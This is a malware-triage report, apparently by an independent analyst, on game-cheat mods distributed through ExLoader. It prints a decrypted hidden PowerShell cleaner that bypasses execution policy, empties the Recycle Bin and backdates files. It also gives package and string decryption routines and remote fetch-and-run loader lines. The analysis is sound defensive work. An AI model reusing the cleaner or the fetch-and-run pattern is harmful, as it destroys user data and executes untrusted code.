[← Vacbin](../README.md)

# ExLoader: every mod in the catalog

Short answer: **none of the 141 mods turned out to be a RAT, a stealer or a dropper, but five of them do things to your PC you should know about. Four files I couldn't see into.**

[The SharkHack report](sharkhack/README.md) covered ExLoader itself and one CS2 cheat. This one covers the rest of the catalog. I downloaded every package ExLoader would hand out, decrypted all of them offline, and checked each one for network code, credential access, persistence, hidden payloads and anything aimed at the user rather than the game.

| | Mod | What it does to you |
|---|---|---|
| 1 | **Celestial** (Minecraft 1.12.2) | Programmed to send your public IP, Windows user name and PC name to the developer's Discord when the client starts, and again for every server you join. |
| 2 | **Extender** (CS:GO legacy) | Installs a signed driver with a known vulnerability (CVE-2020-12446) and an unsigned kernel driver. Both give programs raw access to physical memory. |
| 3 | **Night DLC / Nightix** (Minecraft) | Has a "self-destruct" module that runs hidden PowerShell. It edits the Everything search tool's settings, deletes Recent-file shortcuts and **empties your whole Recycle Bin**. |
| 4 | **MayrrX64** (Garry's Mod) | Reads the Steam login (refresh) tokens saved on your PC for its account switcher. After you quit, it runs a hidden PowerShell cleaner that backdates file timestamps. |
| 5 | **HPP v4** (CS 1.6) | Programmed to send a serial number derived from your hardware to its vendor's licence server. |

Everything else behaved like the cheat it claims to be. One more is worth knowing about: **BaffClient** (Rust) shipped with an IP-and-username logger, and in the build ExLoader serves, someone has patched that logger out with 8 KB of NOPs.

What I couldn't assess: both **XONE** launchers (CS2) and **NAIM** are packed with commercial protectors, and Celestial's 1.16.5 build runs on a 65 MB protected native library. I'm calling those *undetermined*, not clean.

Everything below is static analysis. Nothing was run. Domains are defanged. I left out embedded secrets (Discord webhook tokens) and the personal name on one code-signing certificate.

---

## Contents

1. [What was analysed](#what-was-analysed)
2. [How I worked](#how-i-worked)
3. [Findings](#findings)
   - [1. Celestial 1.12.2 reports you to Discord](#1-celestial-1122-reports-you-to-discord)
   - [2. Extender ships two kernel drivers](#2-extender-ships-two-kernel-drivers)
   - [3. Night DLC / Nightix self-destruct empties your Recycle Bin](#3-night-dlc--nightix-self-destruct-empties-your-recycle-bin)
   - [4. MayrrX64 handles Steam login tokens](#4-mayrrx64-handles-steam-login-tokens)
   - [5. HPP v4 licence check](#5-hpp-v4-licence-check)
   - [6. BaffClient had a logger; someone patched it out](#6-baffclient-had-a-logger-someone-patched-it-out)
   - [7. What I couldn't see into](#7-what-i-couldnt-see-into)
   - [8. Code that arrives later](#8-code-that-arrives-later)
4. [Things that looked bad but weren't](#things-that-looked-bad-but-werent)
5. [Checks against official releases](#checks-against-official-releases)
6. [Antivirus detections](#antivirus-detections)
7. [Limits](#limits)
8. [If you already ran one of these](#if-you-already-ran-one-of-these)
9. [Appendix: every mod](#appendix-every-mod)

---

## What was analysed

The catalog is the one ExLoader 4.0.69+3386 downloads (`offline/modifications.dat`, SHA-256 `994bf599…ac05`, decoded in the SharkHack report). It lists 141 mods. Across all their versions that's 348 package files.

| | Count | Notes |
|---|---:|---|
| Mods in the catalog | 141 | CS2, CS:GO legacy, CS:S, CS 1.6, Rust legacy, TF2, L4D2, Dota 2, GTA V, Garry's Mod, Among Us, Phasmophobia, Lethal Company, Roblox, Minecraft and others |
| Package files listed | 348 | One per mod version |
| Found on the content host | 333 | DoomsDay's 12 versions and Enigma V3's Dota 2 build return 404; two requests timed out |
| Android APKs (skipped) | 12 | Pirated Geometry Dash, Null's Brawl/Clash, Standoff 2 mods, Toca Boca. Not Windows threats, not analysed |
| **Windows packages downloaded and decrypted** | **321** | Unique files (two catalog entries share one), 1.2 GB, fetched 26 December 2026 |
| Extra components (archives, drivers, runtimes) | 106 | 612 MB from ExLoader's host, plus 65 files mirrored from other projects |

The 321 packages unpacked to 96 Windows executables or DLLs, 150 JAR/ZIP archives, 70 text files (mostly Roblox loaders and launch paths), 4 Windows shortcuts and 1 JSON data file. Inside those were 211 PE files and several thousand Java classes.

## How I worked

Same rules as the SharkHack report: no sample was executed, no login, no scanner uploads. Every file from ExLoader's servers was saved with an `.inert` suffix and a `Zone.Identifier` stream, using exclusive create. The only requests to ExLoader were anonymous GETs for public files.

**Download names.** The loader builds each package URL from the catalog (`getModificationsDataFilePath` at `0xb714f8` in the 4.0.69+3386 `app.so`):

```
hxxps://data.exloader[.]net/modifications/<modId>_<revision>.dat
hxxps://data.exloader[.]net/modifications/<modId>_<revision>_<versionName>.dat   # per-version builds
```

`<versionName>` is the first `;`-separated part of the version label with every character outside `[a-zA-Z0-9._]` replaced by `_`, e.g. `177_1796160216_Counter_Strike_2.dat`. Component archives under `/zip/` and `/tools/` return 404 to a browser and 200 to the user agent `Dart/3.9 (dart:io)`, so I used that.

**Decryption.** All 321 packages use the format described in [the SharkHack report](sharkhack/README.md#decrypting-the-module): a 12-byte nonce, then IETF ChaCha20, then XZ, GZip or Zstd. The key is the same for every package:

```python
key = hashlib.sha256(str(mod_id).encode()).digest()
```

321 out of 321 decrypted with their own mod ID. No package needed a server-side secret.

**Triage.** A script walked every archive recursively and parsed every PE (imports, exports, sections, entropy, signatures, overlays, embedded PEs, PDB paths) and every Java class constant pool. It flagged network APIs, URLs, browser, Discord, Steam and wallet paths, persistence, shell use, Defender tampering and mining strings. Then I looked at each hit by hand. Most hits were noise ([see below](#things-that-looked-bad-but-werent)). The real ones are the findings.

For the hits that mattered I went to the code: Capstone disassembly, Ghidra 12.2 headless decompilation of the relevant functions, and `javap` bytecode for the Java clients. For encrypted strings I reimplemented the decryptor offline (Nightix) rather than run anything.

---

## Findings

### 1. Celestial 1.12.2 reports you to Discord

**Verdict: riskware (undisclosed tracking).** It doesn't steal passwords or tokens, but it reports who and where you are to the developer without asking.

| Artifact | SHA-256 |
|---|---|
| Component `zip/Celestial_1.12.2_light.tar.xz` | `2bf8a689a26545bab82eaca53f2859655dabe16ae7e8646551e401837a766036` |
| `minecraft.jar` inside it | `8ce572b519ae547e39b85ded7330cb1e77974fc90f8764644e718c1503df8472` |

ExLoader installs this to `%APPDATA%\Calestial_1.12.2` and starts it with its own Java (`{javaExe}` is the whole launch package). Three classes in the obfuscated jar contain hard-coded `discord[.]com/api/webhooks/…` URLs:

- **`a/UU`**, the client's core class, builds an embed titled **"Celestial Audit" / "User started client!"** in method `aBL()`:

  ```
  ldc "Celestial Audit"
  ldc "User started client!"
  ldc "Data:"           getstatic dPr, dPq        // cheat-account name and UID
  ldc "IP:"             invokestatic a/aaA.sA()    // public IP
  ldc "Computer name:"  System.getProperty("user.name") + System.getenv("COMPUTERNAME")
  ldc "Time:"           a/aaA.ig("Europe/Moscow")
  invokevirtual a/UV.execute()                      // POST to the webhook
  ```

- **`a/aaA`** gets the public IP from `hxxps://checkip.amazonaws[.]com` and formats the time.
- **`a/jS`**, the server-connect screen, sends **"Celestial Server Audit"** with the account, the server address and the time whenever you join a server. It also special-cases `play.reallyworld[.]ru`.

So the code hands the developer your IP, Windows account name, PC name and server history whenever the client runs. The code is plainly there. Static analysis can't tell me whether those webhooks are still live.

Celestial's 1.16.5 build is different: its logic lives in a 65 MB protected native library ([#7](#7-what-i-couldnt-see-into)).

### 2. Extender ships two kernel drivers

**Verdict: riskware (high).** Nothing here attacks the user directly, but it puts a hole in Windows' kernel defences.

Extender (mod 2, CS:GO legacy) pulls two components besides its DLL:

| File | SHA-256 | Notes |
|---|---|---|
| `EneIo64.sys` (from `zip/EneIo64.tar.xz`, `7f70c04f…d5c9`) | `38c18db050b0b2b07f657c03db1c9595febae0319c746c3eede677e21cd238b0` | Signed 2014 hardware-utility driver. On [LOLDrivers](https://www.loldrivers.io/drivers/90ecbbf7-b02f-424d-8b7d-56cc9e3b5873/) as vulnerable: **CVE-2020-12446**, arbitrary physical-memory read/write from user mode. Installed to `%USERPROFILE%\AppData\Local\msi\drivers`, a folder named to look like MSI software. |
| `kernel_arch-amd64.sys` (from `zip/Kernel2Arch.tar.xz`, `c7064cf8…1819`) | `a7091718ce345743d11733d0784a6beb477ed6812ed978baaec8e36467bcdc9d` | **Unsigned**, built December 2026. Creates a device named after an unrelated company (`\Device\NetEaseInc64`) and exposes physical-memory access to user mode with weak access control. |
| `kernel_arch-arm64.sys` | `093ebdf8f0e85c948b801f32149290a1da5defcc502c71ac2d932ea2e600f5c2` | ARM64 build of the same driver. |

An unsigned driver can't load normally, and it's built the way manually mapped drivers are. The usual way to load one is through a vulnerable signed driver like `EneIo64.sys`. ExLoader also has a generic `sc create … type=kernel` path (`startDriver` at `0xd95cc0`). Either way, while these drivers are loaded, any program on the PC can read and write kernel memory. That's how malware disables security software, so a cheat that installs them leaves the door open for everything else. I'm deliberately not describing the drivers' interfaces in more detail.

### 3. Night DLC / Nightix self-destruct empties your Recycle Bin

**Verdict: riskware (anti-forensics, destroys user data when used).**

| Artifact | SHA-256 |
|---|---|
| Component `zip/Nightix_mods.tar.xz` | `f28c73c934c89918b90872d079908ceea2157288ce3d841db40d73e38ed4f2d2` |
| `client.jar` | `1c6ae9a17f9cedd593edc3fc1dede2d6e26237288f45b908b29271273cb776d4` |
| `StringPool.dll` (inside the jar) | `dd524325e5aa791b507d4593a1ba2ba6b1c989a44687ec512b3c43f4fc0eda11` |

The client hides its strings. Each class keeps encrypted byte arrays and calls `regullarTech.StringPool.c()`, which extracts `StringPool.dll` to `%TEMP%`, loads it and calls the native `meow()`. I disassembled the DLL's only export (`Java_regullarTech_StringPool_meow`, decryptor at `0x180002110`). It computes SHA-256 of the 4-byte big-endian ciphertext length (the SHA-256 initial constants are inlined), then runs ChaCha20 (constants `expand 32-byte k` are inlined) with that digest as the key and its first 12 bytes as the nonce:

```python
def nightix_string(ct: bytes) -> str:
    d = hashlib.sha256(len(ct).to_bytes(4, "big")).digest()
    return chacha20(key=d, nonce=d[:12], counter=0, data=ct).decode()
```

With that I decrypted all **2,109** protected strings in the 178 classes that use it. Only one module does anything outside the game. Module class `ru/client/ix` writes a script named `sys_cleaner_v2.ps1` to `%TEMP%` and runs it with:

```
powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File "<temp>\sys_cleaner_v2.ps1"
```

The decrypted script, trimmed:

```powershell
$everythingIni = "$env:APPDATA\Everything\Everything.ini"
# appends *FunTime*;*Litka*;*Execution*;*baritone*;*bariton* to exclude_folders / exclude_files,
# then restarts Everything hidden so those folders vanish from its search index
Remove-Item "$env:APPDATA\Microsoft\Windows\Recent\*FunTime*" -Force   # same for *Litka*, *Execution*, *bariton*
$rbPath = "$env:SystemDrive\`$Recycle.Bin"
Clear-RecycleBin -Force -ErrorAction SilentlyContinue
$targetTime = (Get-Date).AddHours(-1)
# sets LastWriteTime/LastAccessTime of every $Recycle.Bin SID folder to an hour ago
```

It also rewrites Minecraft's `logs/latest.log` ("Logs sanitized."). This is meant to defeat the "screen-share checks" moderators on Russian Minecraft servers run with tools like Everything. It only runs when you turn the module on. But `Clear-RecycleBin -Force` deletes **everything** in your Recycle Bin, not just cheat files, and it doesn't ask first.

Apart from the script, the decrypted strings include a VK profile link and nothing else outside the game: no webhooks, upload URLs or credential paths.

### 4. MayrrX64 handles Steam login tokens

**Verdict: riskware (handles your Steam login tokens; anti-forensics).** I found no code that sends them anywhere.

| Artifact | SHA-256 |
|---|---|
| Package `322_1789650973_BETA__x86_x64___Chromium___64_bit_binaries.dat` | `5387a3d1a61ac11da3d2671edac98b5e6e95941542cc5eee21d1ba21606ebc89` |
| Decrypted DLL | `0c67d4ea2a00e200064a2225d9cb086338fc350c93e16813b18adbd9d5cba038` |

MayrrX64 is a Garry's Mod (x86-64 branch) cheat with an in-game **account switcher**. Its strings describe it:

```
Signs in with a Steam refresh token instead of a password.
[AS] token vault: picked up Steam's cached token for '%s'
\config\loginusers.vdf  \config\local.vdf  \Steam\config\local.vdf
# mayrrX64 Steam refresh tokens - account<TAB>steamid64<TAB>DPAPI blob (hex)
```

It reads the refresh tokens Steam caches in `local.vdf`, which grant access to your account without a password, and stores them in its own file, protected with `CryptProtectData` (DPAPI, imported from `crypt32.dll`). The DLL imports no network libraries, and I found no networking code beyond the Steam client interfaces it calls inside the game. That's consistent with a local account switcher, not a stealer. Still, a cheat DLL now keeps a copy of your Steam login tokens, and any later update or malware that reads that file gets your account.

It also has a "Data cleaner". After the game exits, it starts a hidden PowerShell (`-NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand`, script at file offset `0x35e400` in the DLL). The script waits for the game's PID, then:

- deletes Garry's Mod's `cl.db`/`mn.db` (and their `-journal`/`-wal`/`-shm`) and `.dmp`/`.mdmp` crash dumps;
- renames `*.dll` in one game folder to `*.dll.disabled`;
- sets creation, access and write times on selected game files and folders to a random date **150–900 days in the past**.

That's aimed at server-side anti-cheat evidence in the game folder, not at your documents. Defender flags the decrypted DLL as `Trojan:Win32/Wacatac.B!ml`, a machine-learning verdict.

### 5. HPP v4 licence check

**Verdict: riskware (sends a hardware identifier to a third party).**

HPP v4 (CS 1.6, DLL SHA-256 `721ceefdbc73e9f9f3f15711489e2a43f7737bc0dd70ed6f01c8f284bc1b158d`) imports WinINet plus `GetUserNameA`, `GetCurrentHwProfileA` and CryptoAPI hashing. Around file offset `0x116bac`:

```
pushad[.]su   GET   User-Agent: License   c:\
/WebPanel/gate.php?day=   license-success-ok-   gate.php?serial=   check.php?serial=
```

It's programmed to hash identifiers from your PC into a serial and check it against the vendor's panel at `pushad[.]su`. That's ordinary for a paid cheat. Here, though, it's served by a third-party loader, so your hardware ID goes to a server neither you nor ExLoader controls. Defender blocked the decrypted file as `Trojan:Win32/Tiggre!rfn` before Ghidra could load it, so I didn't trace whether the crack bypasses this check.

### 6. BaffClient had a logger; someone patched it out

**Verdict: no malware found in the served build.**

BaffClient (Rust legacy, devblog 236; package `172_1758983180__PirateClient___236_devblog.dat`, DLL SHA-256 `f1c339c66b7769a7af22db076dcffd8d15efe2c3f166885234e1b2cb1293585f`) contains pieces of a Discord webhook message:

```
Mozilla/5.0 … &avatar_url= … , :man_detective:IP:
```

Following the code (virtual addresses at image base `0x180000000`):

- `0x18005e0b0` is a small HTTP GET helper: `InternetOpenA("Mozilla/5.0")` → `InternetOpenUrlA(url)` → `InternetReadFile`. I found no direct `call` to it.
- `0x18005e620` calls `GetUserNameA` at `0x18005e654`. Then come **8,284 bytes of `0x90` (NOP)**, up to `0x1800606b6`. There's one more 353-byte NOP run at `0x180060952`. Compiler padding never looks like this.
- The `&avatar_url=` and `IP:` strings at `0x1801b4438` have no references left.

The original BaffClient sent your Windows user name and IP to a webhook. In the build ExLoader serves, that code has been NOP'd out. Whoever repacked it removed the logger but left its strings behind.

### 7. What I couldn't see into

**Verdict: undetermined.** Not evidence of malware, but I can't call them clean.

| Mod | File | SHA-256 | Why |
|---|---|---|---|
| Ext/Int. XONE (104, "advert") | Launcher EXE | `3ecd6adba0e3118986633679bc68b0154b013c511c0c87b7182a7e8119e53d15` | Code sections are virtual (raw size 0, unpacked at runtime). Imports `URLDownloadToFileA`, WinHTTP, `ShellExecuteExA`, registry writes and `AdjustTokenPrivileges`, but no readable URLs. |
| Ext. XONE Free (126) | `Launcher.exe` (xone[.]fun) | `330c539dc1b38f19aa3f3df801d6594f660067f498d650dc282393fcb44e577f` | Same protector (`.xo0`/`.xo1`/`.xo2` sections), almost no visible imports. |
| NAIM Free (154) | `naim.exe` (112 MB) | `93d4471cccc07893caa06eedd9eb4c19ada716e8acfb878c959be82945c9bb67` | Themida. Talks to `api.neuralaim[.]ru`. |
| Celestial 1.16.5 (111) | `natives/Celestial.dll` (65 MB) | `1f1b98f8e125340b5b639e3b0254eaca6380c60e686a785176034d228714317a` | Protected native library carrying the client logic. |

Both XONE launchers carry an Authenticode signature from a GlobalSign code-signing certificate issued to a Russian sole proprietor in Ryazan Oblast (I read the certificate; I didn't validate the chain), so they're probably the vendor's own launchers. A signature tells you who signed a file, not what it does. These are the files to look at again with dynamic analysis in a VM.

### 8. Code that arrives later

Some mods are clean in the package but fetch code from somewhere else when they run. Static analysis of the package can't vouch for that code.

- **Roblox "script" mods (24 mods, 64 files).** Every one is a one-line `loadstring(game:HttpGet("…"))()`. The URLs point to 46 × `raw.githubusercontent[.]com`, 5 × `pastebin[.]com` and a scattering of `api.luarmor[.]net`, `gitlab[.]com`, `zaphub[.]xyz`, `scripts.sorinservice[.]online`, `api.junkie-development[.]de`, `files.vapevoidware[.]xyz`, `paste[.]ee`, a `gist` and a `bit[.]ly` link. Whoever controls those repositories controls what runs the next time you click the mod, inside an executor with file-system access.
- **Xeno** (`Xeno.dll` `6a697588…ba4a`) downloads its Roblox offsets from `xeno-now.pages[.]dev/ep.zst.enc`, with `pastebin[.]com/raw/…` as a fallback, and runs a local web server on `localhost`. The `CurrentVersion\Run` string in `XenoUI.dll` belongs to an optional "start automatically" setting. **Solara** is a Rust executor with no hard-coded remote hosts.
- **Lua HTTP APIs.** Fatality, RazeHack, RaweTrip (libcurl), WarframeHelper (Pluto) and Heaven-hook give their Lua scripts an HTTP or DNS API. I decompiled the WinINet/WinHTTP callers in Fatality (`FUN_10657000`) and RazeHack (`FUN_1021bbd0`). Both build requests from a script-supplied object and return the response to a Lua callback. Heaven-hook also exposes `get_hwid`, `get_mac_address`, `get_disk_serial`, `get_username` and `get_computername` to scripts. The cheats themselves don't send anything, but any Lua script you load can.
- **YeahNOT** ships two versions. The "OriginalLauncher" (.NET, `0c4b8348…e9b0`) downloads `hxxp://yeahnot[.]ru/files/fstub.dll` when it runs.
- **Minecraft launcher profiles.** Aristois, Impact and one Inertia version are only JSON profiles. The client JAR comes at launch from `maven.aristois[.]net`, Impact's GitHub releases or `inertiaclient[.]com`, alongside Mojang, Fabric and Maven Central libraries.
- **Oxware** (CS 1.6, [open source](https://github.com/oxiKKK/oxware)) looks up your public IP from `api.ipify[.]org`, `ipinfo[.]io` and `myexternalip[.]com`. It makes GET requests only; I found no upload.

---

## Things that looked bad but weren't

Keyword scanners will flag a lot of this catalog. These were the hits I checked and threw out:

| Hit | Where | What it really is |
|---|---|---|
| `Clipper` (clipboard hijacker) | DuneCore, Vantix, ExHack, Claude's External, ProjectLocker, most ImGui cheats | `ImGuiListClipper`, Dear ImGui's list-virtualisation helper |
| `monero` (miner) | Enigma V3, Sikira | Simple Icons/Font Awesome brand-name list embedded with an icon font |
| `RandomX`, `AccessToken`, `Clipper` | Gamesense/Skeet crack | A JSON map of Windows API names (`Dns_GetRandomXid`, `GetClipboardAccessToken`, `IWICImagingFactory_CreateBitmapClipper_Proxy`) used by the crack's import resolver |
| `randomX` | Night DLC `Rotate.class` | A variable name in the aim-rotation code |
| `pushover[.]net` | Gamesense/Skeet crack | Gamesense's Lua `pushover` library |
| `SSFn` (Steam sentry file) | RaweTrip, XONE Free, Inertia, eVOL textures | Random bytes in compressed data or obfuscated class names (`inertia/hzrU.sSFn`) |
| `keylog` | Sikira, Solara, OpenSSL builds | Menu text (`keylogeboy`), Rust std, and OpenSSL's `SSLKEYLOGFILE` support |
| `Local State` (Chrome key file) | N3NY000 Menu | Lua UI code: `local state=ui.state(…)` |
| `\Startup\` (persistence) | Legacy Launcher `LL.exe` | MSVC CRT source paths (`appcrt\startup\argv_parsing.cpp`) |
| `Start Menu\Programs\Startup` | Legacy Launcher | `me.cortex.jarscanner`, a **scanner** for the Fractureiser Minecraft malware, checking for its persistence |
| `Stealer` | Fluger, Nightix configs | Minecraft "ChestStealer" modules |
| `ngrok`, `trycloudflare`, `Opera Software` | Fluger, Legacy Launcher | Mozilla's public-suffix list |
| `accessToken` | Every Minecraft client | Mojang/Microsoft login libraries (authlib, MinecraftAuth, OpenAuth); clients need a session to join servers |
| `ipinfo[.]io`, `getAccessToken` | LiquidBounce, Wurst | LiquidBounce's IP panel and alt manager, Wurst's Microsoft login manager; both open source |

## Checks against official releases

Where the upstream project publishes release files, I compared hashes. Only hashes and public release metadata were fetched.

| Client | Served by ExLoader | Byte-identical to an official release |
|---|---:|---:|
| BleachHack | 13 | 13 (GitHub `BleachDev/BleachHack` 1.2.6) |
| ThunderHack | 1 | 1 |
| FDPClient | 1 | 1 (b18) |
| Lambda | 3 | 1 (others not published with digests) |

I couldn't find hashable official files for Wurst, Meteor and LiquidBounce: Wurst and LiquidBounce don't attach JARs to their GitHub releases, and Modrinth doesn't host hacked clients. The bytecode scan found nothing outside their documented features.

All **65** files ExLoader mirrors from other projects (Prism Launcher, Minecraft mods such as Sodium and Baritone, and similar) match upstream: 63 byte-for-byte, and 2 Prism Launcher archives repacked from ZIP to tar.xz with identical contents (32 files, same hashes).

## Antivirus detections

The encrypted packages don't trigger Microsoft Defender. Decrypted copies of three did:

| File | Defender name | My read |
|---|---|---|
| MayrrX64 DLL (`0c67d4ea…a038`) | `Trojan:Win32/Wacatac.B!ml` | ML verdict; see [#4](#4-mayrrx64-handles-steam-login-tokens) |
| Gamesense/Skeet crack `skeet.dll` (`6a881539…6ade`) | `Trojan:Win32/Fragtor!MTB` | Generic; the crack plus a classic `CreateRemoteThread` + `LoadLibrary` injector (`steam.exe`, `4af73811…75da`) |
| HPP v4 DLL (`721ceefd…158d`) | `Trojan:Win32/Tiggre!rfn` | Generic; see [#5](#5-hpp-v4-licence-check) |

Generic and ML detections on cracked cheats are common and don't by themselves mean a RAT. They also don't mean the file is safe.

## Limits

- **Static only.** "Programmed to" is not "observed". I didn't run anything, so I can't say whether a webhook is live, whether a licence server answers, or what packed code does once unpacked.
- **One snapshot.** Packages fetched 26 December 2026 from the 4.0.69+3386 catalog. The server can change any package at any time without the loader changing.
- **Packed and protected code** ([#7](#7-what-i-couldnt-see-into)) is undetermined, not clean. The same goes for heavily obfuscated Minecraft clients (Fluger, NightX, CatLean, VenusWare, Inertia) beyond what string and bytecode scanning reaches. I fully decrypted Nightix's strings; I didn't do the same for the others.
- **Remote code** ([#8](#8-code-that-arrives-later)) was out of reach by design: Roblox scripts, Lua scripts, Minecraft libraries fetched at launch.
- **Not analysed:** the 12 Android APKs, DoomsDay's main JAR (404 for all 12 versions), Enigma V3's Dota 2 build (404) and the Toilet Tower Defense loader (request timed out).
- Hash lookups only cover what upstream publishes. A non-match means "couldn't verify", not "modified".

## If you already ran one of these

- **Celestial 1.12.2:** the developer has your IP, Windows user name and PC name. There's nothing to clean on the PC side. Delete `%APPDATA%\Calestial_1.12.2` if you don't use it.
- **Extender:** delete `%USERPROFILE%\AppData\Local\msi\drivers\EneIo64.sys` and the `kernel_arch-*.sys` files under ExLoader's `com.swiftsoft\extraFiles`. Check for leftover driver services with `sc query type= driver` and remove any you don't recognise. Turn on *Memory integrity* (Windows Security → Device security → Core isolation) and *Microsoft Vulnerable Driver Blocklist*.
- **Night DLC / Nightix:** if you used its self-destruct, whatever was in your Recycle Bin is gone. Check `%APPDATA%\Everything\Everything.ini` for added `exclude_folders` / `exclude_files` entries.
- **MayrrX64:** in Steam, use *Settings → Security → Deauthorize all devices* (or change your password) to invalidate cached refresh tokens, then delete the cheat's token file.
- **HPP v4:** nothing to clean. Your hardware serial was sent to the vendor.
- **Anything with a kernel driver or a Defender exclusion:** see [the ExLoader section of the SharkHack report](sharkhack/README.md#if-you-already-ran-it).

---

## Appendix: every mod

"Packages analysed" is decrypted packages out of package files listed, plus the number of extra components the mod pulls. "No malware found" covers only the analysed build.

| ID | Mod | Game | Delivered as | Packages analysed | Result |
|---:|---|---|---|---|---|
| 138 | AmongUsCosmetics | Among Us | DLL | 1/1 + 1 comp. | No malware found |
| 309 | ProjectOverLight | Among Us | DLL | 1/1 + 1 comp. | No malware found |
| 183 | SickoMenu | Among Us | DLL | 1/1 + 1 comp. | No malware found |
| 154 | NAIM Free | CS2, Apex Legends, CS:GO (legacy), CS: Source, CS 1.6, GTA V, Rust (legacy), Battlefield 4, CoD: Black Ops | shortcut + component | 1/1 + 2 comp. | **Undetermined**: Themida-packed ([#7](#7-what-i-couldnt-see-into)) |
| 187 | ProjectLocker | Battlefield 4 | EXE | 1/1 + 1 comp. | No malware found |
| 188 | SimpleHack | Battlefield 4 | EXE | 1/1 + 1 comp. | No malware found |
| 215 | Spankerfield | Battlefield 4 | DLL | 1/1 + 1 comp. | No malware found |
| 190 | Orion | Borderlands 3 | DLL | 1/1 + 1 comp. | No malware found |
| 232 | Null's Brawl Stars | Brawl Stars | Android APK | 0/1 | Not analysed (Android APK) |
| 116 | AimWarik | CS 1.6 | DLL | 1/1 + 1 comp. | No malware found |
| 117 | Dopamine | CS 1.6 | DLL | 2/2 + 1 comp. | No malware found |
| 90 | EVOL | CS 1.6 | DLL | 2/2 + 2 comp. | No malware found |
| 69 | HPP v4 | CS 1.6 | DLL | 2/2 | **Riskware**: sends a hardware serial to a licence server ([#5](#5-hpp-v4-licence-check)) |
| 105 | Midnight | GTA V, CS 1.6 | advert | 1/1 + 1 comp. | Data only (skin JSON) |
| 120 | Oxware | CS 1.6 | shortcut + component | 2/2 + 1 comp. | No malware found: open source; looks up public IP |
| 328 | DuneCore | CS2 | EXE | 1/1 + 2 comp. | No malware found |
| 177 | Enigma V3 | CS2, Dota 2 | DLL | 1/2 + 5 comp. | No malware found |
| 236 | ExHack | CS2 | DLL | 1/1 | No malware found |
| 126 | Ext. XONE Free | CS2 | EXE | 1/1 + 1 comp. | **Undetermined**: packed, signed vendor launcher ([#7](#7-what-i-couldnt-see-into)) |
| 104 | Ext/Int. XONE | CS2 | advert | 1/1 + 1 comp. | **Undetermined**: packed, signed vendor launcher ([#7](#7-what-i-couldnt-see-into)) |
| 122 | Osiris v2 | CS2 | DLL | 1/1 | No malware found |
| 241 | SharkHack | CS2 | DLL | 1/1 + 2 comp. | No malware found |
| 325 | Vantix Changer | CS2 | DLL | 1/1 + 1 comp. | No malware found |
| 242 | Bigcopypasta | CS: Source | DLL | 1/1 + 1 comp. | No malware found |
| 304 | Claude's External | CS: Source | EXE | 1/1 + 1 comp. | No malware found |
| 98 | Cranium CS | CS: Source | DLL | 1/1 | No malware found |
| 164 | Epoximotion | CS: Source | DLL | 3/3 + 2 comp. | No malware found |
| 118 | GiftHook | CS: Source | DLL | 1/1 + 1 comp. | No malware found |
| 119 | NDh | CS: Source | DLL | 1/1 + 1 comp. | No malware found |
| 162 | UltraHook | CS: Source | DLL | 1/1 + 1 comp. | No malware found |
| 79 | VisualsReborn | CS: Source | DLL | 1/1 | No malware found |
| 323 | ZHook | CS: Source | DLL | 1/1 + 1 comp. | No malware found |
| 80 | Aimware | CS:GO (legacy) | DLL | 2/2 | No malware found |
| 139 | Airflow Beta | CS:GO (legacy) | DLL | 1/1 + 1 comp. | No malware found |
| 91 | Alphen | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 7 | CSGOSimple | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 97 | cshSkins | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 298 | Evolve.xyz | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 2 | Extender | CS:GO (legacy) | DLL | 1/1 + 3 comp. | **Riskware**: vulnerable signed driver + unsigned physical-memory driver ([#2](#2-extender-ships-two-kernel-drivers)) |
| 36 | Fatality.win | CS:GO (legacy) | DLL | 1/1 | No malware found: Lua `http` API for scripts |
| 12 | FluidAim | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 237 | Gamesense/Skeet | CS:GO (legacy) | DLL | 1/1 + 2 comp. | No malware found: cracked build + LoadLibrary injector |
| 93 | ILikeFeet | CS:GO (legacy) | DLL | 1/1 + 1 comp. | No malware found |
| 82 | Luno Free | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 10 | Onetap v3 | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 114 | Onetap v4 | CS:GO (legacy) | DLL | 1/1 + 1 comp. | No malware found |
| 5 | Osiris | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 9 | Qo0 | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 39 | RaweTrip | CS:GO (legacy) | DLL | 1/1 + 1 comp. | No malware found: Lua `http` API for scripts |
| 100 | RyzeXTR | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 68 | YeahNOT | CS:GO (legacy) | DLL | 2/2 | No malware found: original launcher fetches a DLL from the vendor ([#8](#8-code-that-arrives-later)) |
| 239 | Null's Clash Of Clans | Clash of Clans | Android APK | 0/1 | Not analysed (Android APK) |
| 135 | Cranium BO1 | CoD: Black Ops | DLL | 1/1 + 1 comp. | No malware found |
| 179 | D2JSR | Dota 2 | shortcut + component | 1/1 + 2 comp. | No malware found |
| 170 | Ext. D2Patcher | Dota 2 | EXE | 1/1 + 1 comp. | No malware found |
| 178 | Minify | Dota 2 | launch path + component | 1/1 + 2 comp. | No malware found |
| 66 | N3NY000 Menu | GTA V | EXE | 1/1 + 1 comp. | No malware found |
| 83 | YimMenuV2 (Enhanced) | GTA V | DLL | 2/2 + 2 comp. | No malware found |
| 250 | Chieftain.cc FREE | Garry's Mod | EXE | 1/1 + 1 comp. | No malware found |
| 313 | EoHack | Garry's Mod | DLL | 1/1 + 1 comp. | No malware found |
| 322 | MayrrX64 | Garry's Mod | DLL | 1/1 + 1 comp. | **Riskware**: reads Steam refresh tokens; hidden cleaner ([#4](#4-mayrrx64-handles-steam-login-tokens)) |
| 227 | Geometry Dash | Geometry Dash | Android APK | 0/1 | Not analysed (Android APK) |
| 228 | Geometry Dash Lite | Geometry Dash | Android APK | 0/1 | Not analysed (Android APK) |
| 231 | Geometry Dash Meltdown | Geometry Dash | Android APK | 0/1 | Not analysed (Android APK) |
| 230 | Geometry Dash SubZero | Geometry Dash | Android APK | 0/1 | Not analysed (Android APK) |
| 229 | Geometry Dash World | Geometry Dash | Android APK | 0/1 | Not analysed (Android APK) |
| 137 | Lak3DM | HL2: DM | DLL | 1/1 + 1 comp. | No malware found |
| 290 | Heaven-hook | L4D2 | DLL | 1/1 + 1 comp. | No malware found: Lua API exposes HWID/MAC/disk serial to scripts |
